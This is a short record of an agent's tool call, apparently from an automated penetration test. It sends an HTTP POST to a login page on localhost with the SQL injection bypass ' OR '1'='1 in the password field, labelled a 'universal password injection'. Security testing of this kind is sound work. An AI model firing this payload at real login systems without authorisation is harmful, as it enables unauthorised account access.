# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try universal password injection in password field: username=admin\u0026password=' OR '1'='1","directly_call_identifier":"sqli_login_bypass_password_field","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=admin\u0026password=%27%20OR%20%271%27%3D%271","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"}}
```

